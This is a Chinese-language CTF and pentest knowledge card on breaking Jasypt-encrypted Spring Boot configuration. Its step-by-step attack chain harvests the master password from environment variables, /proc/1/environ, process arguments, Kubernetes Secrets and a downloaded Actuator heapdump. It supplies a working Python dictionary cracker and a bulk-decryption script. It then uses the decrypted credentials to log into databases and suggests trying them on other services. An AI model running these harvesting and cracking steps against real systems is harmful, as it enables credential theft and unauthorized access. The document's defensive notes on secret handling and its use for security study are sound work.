---
title: Jasypt配置加密：ENC()格式、密钥泄漏面与离线破解
categories: ["web"]
topics: ["Jasypt", "Spring Boot配置", "密钥泄漏", "离线爆破"]
signals: ["ENC(", "jasypt.encryptor.password", "JASYPT_ENCRYPTOR_PASSWORD", "PBEWITHHMACSHA512ANDAES_256", "heapdump"]
load_when: 配置文件/部署清单里出现ENC(...)密文，或需要从env/configprops/heapdump/命令行里翻Jasypt主密码时
---

# Jasypt配置加密：ENC()格式、密钥泄漏面与离线破解

> **适用版本**：jasypt 1.9.x、jasypt-spring-boot 2.x（默认 `PBEWithMD5AndDES`）与 3.x（默认 `PBEWITHHMACSHA512ANDAES_256`）；Spring Boot 2.x/3.x
> **最后更新**：2026-12-06
> **覆盖**：`ENC(...)` 的解密链路、默认算法与盐/IV 行为、主密码的六类泄漏途径、离线字典爆破的可行性与脚本、K8s 交付的常见错误、改明文绕过及其重启前提
> **参考**：见文末。标注【需实测】的结论本机未验证（无目标环境，仅依据文档与实现语义）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：任何配置文件、`application.yml`、部署清单、CI 变量里出现 `ENC(` 前缀的 Base64 串。看到它就说明"密文可读、密钥不在同一处（理想情况下）"，整道题的目标从"读配置"变成"找主密码"或"绕过解密"。

**5 分钟命令清单**

```bash
# 1) 全仓/全镜像搜密文
grep -rn --binary-files=text 'ENC(' . | head -50
unzip -p app.jar BOOT-INF/classes/application.properties | grep -n 'ENC('
# 2) 找主密码的常见落点：环境变量、启动参数、CI 文件
env | grep -i jasypt; tr '\0' '\n' < /proc/1/environ | grep -i jasypt
ps -eo args | grep -o '\-Djasypt[^ ]*'
grep -rn 'jasypt' .gitlab-ci.yml Jenkinsfile .github/workflows docker-compose.y*ml 2>/dev/null
# 3) Actuator：环境、配置属性、堆转储
for e in env configprops heapdump health; do echo "== $e"; curl -s -o /dev/null -w '%{http_code}\n' "http://<t>:8080/actuator/$e"; done
curl -s http://<t>:8080/actuator/env | grep -i -A2 jasypt
curl -s http://<t>:8080/actuator/heapdump -o heap.hprof && strings -n 6 heap.hprof | grep -i 'jasypt\|ENC(' | head
# 4) 依赖版本（决定默认算法与盐/IV 行为）
unzip -l app.jar | grep -i jasypt
```

**判读表**

| 现象 | 推断 |
| --- | --- |
| 配置里是 `ENC(...)` 但同文件有 `jasypt.encryptor.password=xxx` | 单文件自包含，直接本地解密，无需爆破 |
| `JASYPT_ENCRYPTOR_PASSWORD` 在 env 里 | Spring relaxed binding 直接接管，`/actuator/env` 常见泄漏源 |
| 只有 `-Djasypt.encryptor.password` 在启动命令里 | `ps`/`/proc/<pid>/cmdline`/`docker inspect` 可直接读 |
| `/actuator/heapdump` 200 且文件几 MB 以上 | 密码可能以 `char[]`/`String` 常驻，`strings` 或 MAT 可捞 |
| 依赖是 jasypt-spring-boot 2.x | 默认 `PBEWithMD5AndDES`，爆破成本极低 |
| 依赖是 3.x 且未改算法 | 默认 `PBEWITHHMACSHA512ANDAES_256`，PBKDF2 1000 轮，字典仍很快 |
| 同一明文在两处配置的密文不同 | 正常：随机盐/IV 每次重算；不能靠比对密文判等 |
| 密文在 git 历史里但当前已被清掉 | 翻 `git log -p` / 镜像层，历史不会消失 |

**第二信号**：部署清单里搜不到 `ENC(`，但 `application.properties` 里有 `jasypt.encryptor.password=`（明文或占位符）。这说明"加密"只是形式——主密码与密文同处一份配置，直接本地解密即可，不必碰目标进程。

**判定顺序（先按成本排队，别一上来就跑字典）**

1. 同文件／同目录有没有主密码 → 有就直接解，结束。
2. 环境变量、启动参数、K8s `args` 有没有 → `env`、`ps -eo args`、`kubectl get pod -o yaml`。
3. Actuator 的 `env`／`configprops` 有没有（注意脱敏）→ 全是 `******` 就转 heapdump。
4. 以上都没有才爆破，且必须先用自造密文校准盐/IV 长度。

**密钥材料的四个高发落点**

- 容器环境变量：`docker inspect -f '{{.Config.Env}}' <c>`，或进容器读 `/proc/1/environ`。
- K8s Secret：`kubectl get secret <name> -o yaml` 后 `base64 -d`（Secret 只是编码，不是加密）。
- 启动参数：`ps -eo args | grep -o '\\-Djasypt[^ ]*'`；被截断时读 `/proc/<pid>/cmdline`（`tr '\\0' '\\n'`）。
- JVM 堆：`/actuator/heapdump` 下载 `.hprof`，MAT 里按 `StandardPBEStringEncryptor` 找 `char[]`。

## 核心知识点

### 1. `ENC(...)` 的解密链路与时机

jasypt-spring-boot 用一个 `BeanFactoryPostProcessor` 把每个 `PropertySource` 包成可解密版本：读取属性时先看是否匹配 `property-prefix`/`suffix`（默认 `ENC(` 与 `)`），命中则调 `StringEncryptor.decrypt` 并**缓存**结果。关键推论：

- 解密发生在**启动期**的属性首次读取，之后走缓存，运行期改配置不会自动重解密。
- 因此"把 `ENC(...)` 改成明文"必须重启进程（见变体一节）。
- 主密码是唯一密钥材料，算法/盐/IV 参数都在配置里公开可见，安全性 100% 取决于主密码保密。

### 2. 默认算法与参数（2.x vs 3.x）

| 项 | jasypt-spring-boot 2.x | 3.x |
| --- | --- | --- |
| 算法 | `PBEWithMD5AndDES` | `PBEWITHHMACSHA512ANDAES_256` |
| 密钥派生 | MD5 弱派生 | PBKDF2-HMAC-SHA512 |
| 迭代次数 | 1000（`key-obtention-iterations`） | 1000（同） |
| 盐 | `RandomSaltGenerator` | `RandomSaltGenerator` |
| IV | 无 IV 概念 | `RandomIvGenerator` |
| 输出 | Base64(盐‖密文) | Base64(盐‖IV‖密文) |

- 属性名固定：`jasypt.encryptor.password`、`.algorithm`、`.key-obtention-iterations`、`.salt-generator-classname`、`.iv-generator-classname`、`.string-output-type`、`.property-prefix`、`.property-suffix`。
- 输出格式是 `salt + iv + ciphertext` 的裸拼接再 Base64，**没有字段分隔符**，所以爆破脚本必须把盐长/IV 长当参数校准（不同算法与版本默认值不同，历史 8 字节、配合 AES-256 常见 16 字节，需核实目标实际值）。
- 校准时最稳的办法：用同版本 CLI 加密一个已知串再解回来，确认参数，然后才去跑字典。

**校准步骤（必做，否则正确密码也会被判错）**

```bash
# 1) 造一条已知密文（算法与目标一致）
java -cp jasypt-1.9.4.jar org.jasypt.intf.cli.JasyptPBEStringEncryptionCLI \
  input=FAKE password=known algorithm=PBEWITHHMACSHA512ANDAES_256 \
  ivGeneratorClassName=org.jasypt.iv.RandomIvGenerator
# 2) 用脚本解它：解不回说明 salt_size/iv_size/iters 猜错，先改脚本再谈目标
# 3) Base64 解码后 strlen 必须是 salt+iv+16 的整数倍，可反推盐/IV 长度
```

| 目标特征 | 建议参数起点 | 说明 |
| --- | --- | --- |
| jasypt-spring-boot 3.x，未改配置 | salt 16 / iv 16 / iters 1000 / AES-256-CBC | PBKDF2-HMAC-SHA512，最常见的组合 |
| jasypt-spring-boot 2.x | 无 IV，DES 派生（MD5） | 盐长常见 8，需核实实际值 |
| 配置里显式写了 `algorithm` | 以配置为准 | 别信"默认值"，一切以文件为准 |
| 密文长度很小（<32 字节原始） | 大概率不是 AES-256 | 可能只加密了短串或用了老算法 |

### 3. 主密码的六类泄漏途径

1. **环境变量**：`JASYPT_ENCRYPTOR_PASSWORD`（relaxed binding 直接映射到 `jasypt.encryptor.password`）。可通过 `/actuator/env`、容器 `inspect`、`/proc/1/environ`、崩溃日志读到。
2. **Actuator 配置端点**：`/actuator/configprops` 会暴露 `EncryptorConfigurationProperties`；`/actuator/env` 默认把含 `password` 的键做 sanitize（显示 `******`），但 Boot 3 起 `management.endpoint.env.show-values=ALWAYS` 可整体关掉脱敏，老版本/自定义 `sanitize` 也会漏。
3. **heapdump**：`/actuator/heapdump` 下载 `.hprof`，`StandardPBEStringEncryptor` 持有所需的密码 `char[]`，`strings` 或 MAT 的 "Path to GC Roots" 能定位；这是低门槛高收益路径。
4. **命令行参数**：`-Djasypt.encryptor.password=...` 在 `ps -ef`、`/proc/<pid>/cmdline`、`docker inspect .Config.Cmd`、K8s `kubectl get pod -o yaml`（`spec.containers[].args`）里明文可见。
5. **CI/CD 变量**：GitLab CI 的 `variables:` 明文入仓、`set -x` 把变量打进 job log、构建产物里残留的 `.env`、流水线里 `echo $JASYPT_PASSWORD`。
6. **同处存放/历史遗留**：主密码与密文同文件、`application-local.properties` 提交未删、fat jar 里 `BOOT-INF/classes` 留了开发配置、`SPRING_APPLICATION_JSON` 内联。

### 4. 盐与 IV：为什么同一密码每次密文不同

- `RandomSaltGenerator` / `RandomIvGenerator` 每次加密都取新随机值并**写进密文前缀**，所以同一明文、同一密码会产出完全不同的 `ENC(...)`。推论：不能靠"两处密文相同"判断密码相同，也不能用密文比对做密钥校验。
- 若配置改成 `ZeroSaltGenerator` 或固定盐/IV（`StringFixedSaltGenerator`、固定 IV），输出就确定化——这既是"可复现构建"的诱惑，也是弱点：攻击者一次撞库成功即可批量解所有环境的密文。
- 盐不是秘密，它的作用只是防彩虹表；IV 也不是秘密，只保证相同明文不同密文。**唯一秘密是主密码**。

### 5. 离线字典爆破的可行性与成本

- 算法公开、盐/IV 在密文里、参数在配置里 → 只要有 `ENC(...)` 就能离线无限次尝试，无需接触目标。
- `PBEWITHHMACSHA512ANDAES_256` + 1000 轮 PBKDF2 的单次成本约毫秒级（Python `hashlib.pbkdf2_hmac`），CPU 单核每秒数百到数千次，10 万级字典几分钟内跑完【需实测，取决于机器与盐长校准】。
- 真正决定成败的是字典质量：`jasypt`、`springboot`、`dev`、`prod2024`、`changeme`、`company@123`、项目名变体。CTF 里几乎总是弱口令或从别处泄漏的密码。
- 若目标用了 2.x 的 `PBEWithMD5AndDES`，成本再降一个数量级，且可以用 `hashcat`/`john` 的通用 PBE 模式，甚至 GPU 加速。

### 6. Kubernetes 交付的常见错误姿势

- **Secret 不是加密**：`data:` 只是 Base64，`kubectl get secret -o yaml | base64 -d` 即明文；任何有 `get secret` 权限的 ServiceAccount 都能读。
- **主密码与密文同放一个 ConfigMap**：等于没加密，只是换了个文件。
- **`envFrom: secretRef` 全量注入**：所有环境变量进 `/proc/1/environ`，任何 RCE/日志泄漏都能带出主密码；应只挂需要的键，或用文件挂载 + 应用内读取。
- **RBAC 过宽**：自定义 `view` 类 Role 打包了 `secrets get/list`、`edit` 角色天然可读 Secret、CI 的 ServiceAccount 拥有集群级读权限。
- **Secret 写进 Helm values / GitOps 仓库**：明文入 git 历史，加密只发生在"提交之后"就毫无意义。
- **多环境共用一把主密码**：dev 泄漏即 prod 沦陷。

## 攻击链与解题流程

### Step 1 · 定位密文与配置项

**目的**：确认是否 Jasypt、用的哪个算法、盐/IV 参数，拿到至少一条 `ENC(...)`。
**命令**：
```bash
grep -rn --binary-files=text -E 'ENC\([A-Za-z0-9+/=]+\)' . | head -20
unzip -p app.jar BOOT-INF/classes/application.properties | grep -nE 'ENC\(|jasypt'
unzip -l app.jar | grep -i 'jasypt-spring-boot'
```
**前提**：能读源码/配置/jar。
**失败分支**：只有密文没有 `jasypt.*` 配置 → 可能算法是自定义 bean，查 `@Bean StringEncryptor`；完全搜不到 `ENC(` → 加密的是别的框架（如 Spring Cloud Config 的 `{cipher}`），换思路。

### Step 2 · 在主密码的可能落点逐个排查

**目的**：优先"直接拿密码"，爆破只是兜底。
**命令**：
```bash
env | grep -i jasypt; tr '\0' '\n' < /proc/1/environ | grep -i jasypt
ps -eo pid,args | grep -i jasypt
curl -s http://<t>:8080/actuator/env | python -m json.tool | grep -i -B2 -A4 jasypt
curl -s http://<t>:8080/actuator/configprops | grep -i -A6 jasypt
```
**前提**：能访问目标进程或 Actuator（`env`/`configprops` 通常需 `management.endpoints.web.exposure.include`）。
**失败分支**：全是 `******` → 转 heapdump；Actuator 404 → 试 `env` 的分段路径 `/actuator/env/jasypt.encryptor.password`（部分版本仍会返回脱敏值，但可判断是否存在）。

### Step 3 · heapdump 里捞密码

**目的**：从内存镜像恢复主密码，绕开端点脱敏。
**命令**：
```bash
curl -s http://<t>:8080/actuator/heapdump -o heap.hprof
ls -lh heap.hprof
strings -n 6 heap.hprof | grep -iE 'jasypt|encryptor' | head -30
# 或用 MAT/jhat 按类名 StandardPBEStringEncryptor 找字段
```
**前提**：`heapdump` 端点暴露（Boot 默认不暴露，需显式 include）。
**失败分支**：只有 `ENC(...)` 没有密码 → 密码可能已从 `String` 转 `char[]` 后置空，`strings` 抓不到；改用 MAT 打开 `char[]` 实例搜 ASCII；仍无 → 走爆破。

### Step 4 · 离线字典破解

**目的**：在拿到密文与参数后，本地穷举主密码。
**命令**：
```bash
# 先用同版本 CLI 校准盐长/IV 长，再跑脚本
java -cp jasypt-1.9.4.jar org.jasypt.intf.cli.JasyptPBEStringEncryptionCLI \
  input=test password=test algorithm=PBEWITHHMACSHA512ANDAES_256 \
  ivGeneratorClassName=org.jasypt.iv.RandomIvGenerator
python jasypt_brute.py --enc 'ENC串内层Base64' --dict rockyou.txt --salt-size 16 --iv-size 16
```
**前提**：已知算法；字典里有正确密码；参数校准正确。
**失败分支**：全部候选都解不出 → 密码不在字典（扩大字典/规则变形）；盐长猜错会导致"正确答案也解不出"——务必先用自造密文验证脚本自洽。

### Step 5 · 用解出的密码落地利用

**目的**：把主密码转成实际权限（数据库、第三方 API、内网服务）。
**命令**：
```bash
# 解密其余全部属性，找高价值凭据
grep -rhoE 'ENC\([^)]+\)' . | sort -u | while read -r e; do
  echo "== $e"; python jasypt_dec.py --enc "$e" --password '<pass>'; done
mysql -h <db> -u <user> -p'<decrypted>'   # 或直接打内网 API
```
**前提**：密文覆盖数据库/Redis/对象存储等真实凭据。
**失败分支**：解出来的只是无权限的只读账号 → 继续在配置里找 admin/内部 token；密码被多环境复用 → 拿去撞其他服务（注意授权边界）。

## 常见变体与绕过

- **改成明文 + 重启**：直接把 `ENC(xxx)` 替换成明文最省事，但 `EncryptablePropertySource` 已缓存解密结果，**必须重启**（或触发 `refresh`）才生效。CTF 里若给了重启/部署权限，这是最短路径。
- **`/actuator/env` 写属性**：部分版本允许 `POST /actuator/env` 覆盖属性（需端点写权限），但已缓存的值不会自动重算，通常仍要配合刷新才生效【需实测】。
- **Spring Cloud `@RefreshScope` + `/actuator/refresh`**：真正能让运行期重新解密的组合；没有它就只能重启。
- **只加密了部分键**：`jasypt.encryptor.property-prefix` 被改过（如 `SEC(`），搜 `ENC(` 会漏；先确认前缀。
- **自定义 `EncryptablePropertyDetector`**：允许"不以 `ENC(` 开头"的密文，按项目自定义规则识别。
- **算法被显式降级**：配置里写死 `PBEWithMD5AndDES` 只为兼容旧数据，等于自降强度。
- **主密码由外部注入而非配置**：`jasypt.encryptor.password` 来自 Vault/KMS/启动脚本，此时重点转向 K8s Secret、initContainer 脚本、entrypoint 里的 `export`。
- **多环境同密文**：同一 `ENC(...)` 出现在 dev/prod，说明共用主密码，dev 的泄漏可平移。
- **主密码走 KMS/Vault**：`jasypt.encryptor.password` 由启动脚本从外部拉取，配置里只剩占位符；此时重点转向 entrypoint、initContainer 与 ServiceAccount 权限。
- **`jasypt.encryptor.password` 被写成 `${JASYPT_PW}` 占位符**：Spring 会先解析占位符再交给 encryptor，占位符来源（env/`spring.config.import`）才是真正的秘密位置。
- **`string-output-type` 改成 hex**：`ENC(...)` 里不是 Base64，`base64 -d` 会直接报错，需要先确认输出类型再解码。
- **jasypt 未真正生效**：只加了依赖没加 `@EnableEncryptableProperties`（或没走 starter），`ENC(...)` 会被当成字面量直接注入，运行期报"密码错误"而不是解密失败。
- **加密粒度过粗**：整个 datasource URL 被加密，绕过后拿到的连接串里还含内网拓扑信息，别只盯着 password 字段。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 | 备注 |
| --- | --- | --- | --- |
| jasypt | 1.9.4 | CLI 加解密、校准盐/IV 参数 | CLI 类在 `org.jasypt.intf.cli.*` |
| jasypt-spring-boot | 3.0.x / 2.1.x | 确认默认算法与属性名 | 3.x 默认 AES-256 系 |
| Python | 3.10+ | 爆破脚本 | 需 `cryptography`（AES-CBC） |
| cryptography | 42.x | AES-256-CBC 解密 | `pip install cryptography` |
| hashcat | 6.x | 2.x 的 `PBEWithMD5AndDES` GPU 爆破 | 模式需按算法核实 |
| Eclipse MAT | 1.15+ | heapdump 里定位 `char[]`/`String` | 比 `strings` 精确 |
| jq | 1.7 | 解析 Actuator JSON | 端点返回体量大，先过滤 |

**模板 A：`jasypt_brute.py`（离线字典）**

```python
#!/usr/bin/env python3
"""用法: python jasypt_brute.py --enc <base64> --dict rockyou.txt [--salt-size 16] [--iv-size 16]
前提: 目标是 PBEWITHHMACSHA512ANDAES_256（jasypt-spring-boot 3.x 默认）。
先用同版本 CLI 自造一条密文验证参数，再对目标跑，避免盐长猜错导致假阴性。"""
import argparse, base64, hashlib
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

def attempt(blob: bytes, password: str, salt_n: int, iv_n: int, iters: int) -> bytes | None:
    salt, iv, ct = blob[:salt_n], blob[salt_n:salt_n + iv_n], blob[salt_n + iv_n:]
    if len(ct) == 0 or len(ct) % 16:
        return None
    key = hashlib.pbkdf2_hmac("sha512", password.encode(), salt, iters, 32)
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    pt = dec.update(ct) + dec.finalize()
    pad = pt[-1]
    if 1 <= pad <= 16 and pt.endswith(bytes([pad]) * pad):
        return pt[:-pad]
    return None

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--enc", required=True)
    ap.add_argument("--dict", required=True)
    ap.add_argument("--salt-size", type=int, default=16)   # 需按目标版本校准
    ap.add_argument("--iv-size", type=int, default=16)
    ap.add_argument("--iters", type=int, default=1000)
    a = ap.parse_args()
    blob = base64.b64decode(a.enc.strip().removeprefix("ENC(").removesuffix(")"))
    with open(a.dict, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            pw = line.rstrip("\r\n")
            if not pw:
                continue
            if attempt(blob, pw, a.salt_size, a.iv_size, a.iters) is not None:
                print(f"[+] password = {pw!r}")
                return
    print("[-] not found in dictionary")

if __name__ == "__main__":
    main()
```

**模板 B：批量解密已泄漏密码下的全部密文**

```bash
# 依赖: jasypt-1.9.4.jar 在 classpath
grep -rhoE 'ENC\([A-Za-z0-9+/=]+\)' . | sort -u | while read -r line; do
  inner="${line#ENC(}"; inner="${inner%)}"
  out=$(java -cp jasypt-1.9.4.jar org.jasypt.intf.cli.JasyptPBEStringDecryptionCLI \
        input="$inner" password="$JASYPT_PW" algorithm=PBEWITHHMACSHA512ANDAES_256 \
        ivGeneratorClassName=org.jasypt.iv.RandomIvGenerator 2>&1 | tail -1)
  printf '%s\t%s\n' "$line" "$out"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 盐长/IV 长与目标版本不符 | 正确密码也被判为"解不出" | 用同版本 CLI 加密 `test` 再跑脚本，能解回即参数正确 |
| 用 2.x 的算法解 3.x 密文 | 解出乱码或 padding 异常 | 先看 jar 里 jasypt-spring-boot 版本，再确定算法 |
| 直接改 `ENC(` 为明文但不重启 | 改完毫无变化，以为改错文件 | 看进程启动时间是否会变；改完必须重启验证 |
| `/actuator/env` 全是 `******` 就放弃 | 漏掉 heapdump/命令行路径 | 先确认 `show-values`/脱敏配置，再转 heapdump 与 `ps` |
| `strings` 搜不到密码 | `char[]` 未被还原为连续 ASCII | 换 MAT 从 `StandardPBEStringEncryptor` 的字段追引用 |
| 以为 K8s Secret 是"加密存储" | 拿到 Secret 却以为还要破解 | `kubectl get secret -o jsonpath='{.data.x}' \| base64 -d` |
| 拿 dev 主密码直接打 prod | 解密失败，误判为一题两解 | 对比两环境密文是否同一串；不同则主密码不同 |
| 用错 `property-prefix` | `grep 'ENC('` 搜不到任何密文 | 查 `jasypt.encryptor.property-prefix` 实际值 |
| 以为 jasypt 一定生效 | 配置里是 `ENC(...)` 但运行期提示"密码错误" | 确认有 `jasypt-spring-boot-starter` 或 `@EnableEncryptableProperties` |
| 混淆 `char[]` 与 `String` | `strings` 抓不到堆里的密码 | 用 MAT 打开 hprof，搜 `[C` 实例按长度排序 |
| 用同一把主密码解所有环境 | 一半成功一半失败，误判为"部分配置写错" | 比对各环境密文是否同一串，不同则主密码不同 |
| 直接改明文但没重启 | 页面行为毫无变化 | 记录进程启动时间与 PID，确认重启后再测 |
| 忘记密文含盐前缀 | 手工拿密文前 16 字节当密文解，padding 报错 | 先算 `len(raw) - salt - iv` 是否 16 的倍数 |

## 进阶方向

- 研究 `EncryptablePropertySource` 的缓存实现，判断"运行期替换属性"在哪些版本能真正触发重解密（决定能否免重启绕过）。
- 关注 3.x 引入 `PBEWITHHMACSHA512ANDAES_256` 后，旧密文迁移过程中的"双算法共存"配置，往往是降级入口。
- 结合 heapdump 分析，把"找密码"流程脚本化（按类名定位字段 + 提取 `char[]`），减少手工 MAT 操作。
- 评估 `SPRING_APPLICATION_JSON`、`spring.config.import` 等动态配置来源对主密码注入的影响。

## 参考来源

1. jasypt-spring-boot（ulisesbocchio） — https://github.com/ulisesbocchio/jasypt-spring-boot（访问于 2026-12-06）
2. jasypt 官方站（算法与 CLI） — http://www.jasypt.org/（访问于 2026-12-06）
3. jasypt CLI 文档 — http://www.jasypt.org/cli.html（访问于 2026-12-06）
4. StandardPBEStringEncryptor API — http://www.jasypt.org/api/jasypt/1.9.4/org/jasypt/pbe/PBEStringEncryptor.html（访问于 2026-12-06）
5. Spring Boot Actuator Endpoints — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
6. Kubernetes Secrets — https://kubernetes.io/docs/concepts/configuration/secret/（访问于 2026-12-06）
7. OWASP Secrets Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html（访问于 2026-12-06）
8. CWE-312: Cleartext Storage of Sensitive Information — https://cwe.mitre.org/data/definitions/312.html（访问于 2026-12-06）
9. Spring Boot Externalized Configuration — https://docs.spring.io/spring-boot/reference/features/external-config.html（访问于 2026-12-06）
